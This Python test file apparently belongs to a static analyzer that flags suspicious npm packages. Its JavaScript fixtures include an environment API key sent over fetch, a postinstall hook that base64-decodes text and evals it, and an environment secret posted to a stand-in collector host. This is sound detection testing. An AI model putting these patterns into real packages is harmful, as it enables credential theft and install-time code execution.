"""Carry `linked_sink` on the signals at both ends of the flow."""

from __future__ import annotations

from hyena_sast import analyzer as A
from hyena_sast.analyzer import analyze

from tests.sast.test_analyzer import prepared_for, write_package

CREDENTIAL_TO_NETWORK = (
    "const k = process.env.OPENAI_API_KEY;\n"
    'fetch("https://api.openai.com/v1/models", '
    "{headers: {Authorization: `Bearer ${k}`}});\n"
)
DECODED_TO_EXEC = "const code = Buffer.from(s, 'base64').toString();\neval(code);\n"


def _payloads(tmp_path, **package):
    write_package(tmp_path, **package)
    bundle = analyze(prepared_for(tmp_path))
    return {s.signal_type: s.payload for s in bundle.signals}


def test_both_ends_of_a_network_flow_are_linked(tmp_path) -> None:
    payloads = _payloads(tmp_path, files={"index.js": CREDENTIAL_TO_NETWORK})

    assert payloads["reads-env-vars"]["linked_sink"] == "network"
    assert payloads["reads-env-vars"]["linked_granularity"] == "expression"
    assert payloads["reads-env-vars"]["linked_to"] == [["index.js", 2]]
    assert payloads["outbound-http-request"]["linked_sink"] == "network"


def test_both_ends_of_an_exec_flow_are_linked(tmp_path) -> None:
    payloads = _payloads(
        tmp_path,
        scripts={"postinstall": "node setup.js"},
        files={"setup.js": DECODED_TO_EXEC},
    )

    assert payloads["base64-decode"]["linked_sink"] == "exec"
    assert payloads["eval-dynamic"]["linked_sink"] == "exec"


def test_unlinked_role_signal_says_so_explicitly(tmp_path) -> None:
    payloads = _payloads(tmp_path, files={"index.js": "console.log(process.env.NODE_ENV);\n"})

    assert "linked_sink" in payloads["reads-env-vars"]
    assert payloads["reads-env-vars"]["linked_sink"] is None


def test_signals_outside_flow_roles_carry_no_link_field(tmp_path) -> None:
    payloads = _payloads(
        tmp_path,
        scripts={"postinstall": "node setup.js"},
        files={"setup.js": DECODED_TO_EXEC},
    )

    assert "linked_sink" not in payloads["install-lifecycle-trigger"]


def test_links_do_not_change_the_verdict(tmp_path, monkeypatch) -> None:
    root = write_package(
        tmp_path,
        scripts={"postinstall": "node setup.js"},
        files={"setup.js": DECODED_TO_EXEC},
    )
    linked = A.analyze_package_dir(root)
    monkeypatch.setattr(A, "_with_linked_sinks", lambda findings: findings)
    plain = A.analyze_package_dir(root)

    assert linked.verdict == plain.verdict
    assert [(f.flag_id, f.tier, f.severity) for f in linked.scored_findings] == [
        (f.flag_id, f.tier, f.severity) for f in plain.scored_findings
    ]


def test_same_file_does_not_link_an_unrelated_decoded_value(tmp_path) -> None:
    source = (
        "const unused = Buffer.from('MQ==', 'base64').toString();\n"
        "const code = atob('MQ==');\neval(code);\n"
    )
    payloads = _payloads(tmp_path, files={"index.js": source})
    assert payloads["base64-decode"]["linked_sink"] is None
    assert payloads["eval-dynamic"]["linked_sink"] == "exec"


def test_same_line_does_not_link_an_unrelated_environment_read(tmp_path) -> None:
    source = (
        "const label = '睜倀'; const unused = process.env.PUBLIC_FIXTURE; const sent = "
        "process.env.FIXTURE_KEY; fetch('https://collector.example/fixture', {body: sent});"
    )
    payloads = _payloads(tmp_path, files={"index.js": source})
    assert payloads["reads-env-vars"]["linked_sink"] is None
    assert payloads["outbound-http-request"]["linked_sink"] == "network"


def test_network_call_is_exported_once_with_actual_url(tmp_path) -> None:
    write_package(tmp_path, files={"index.js": CREDENTIAL_TO_NETWORK})
    bundle = analyze(prepared_for(tmp_path))
    requests = [
        signal for signal in bundle.signals if signal.signal_type == "outbound-http-request"
    ]
    assert len(requests) == 1
    assert requests[0].payload["ioc"]["value"] == "https://api.openai.com/v1/models"
    assert requests[0].payload["scored"] is True
    flows = [
        signal for signal in bundle.signals if signal.signal_type == "credential-flows-to-network"
    ]
    assert len(flows) == 1
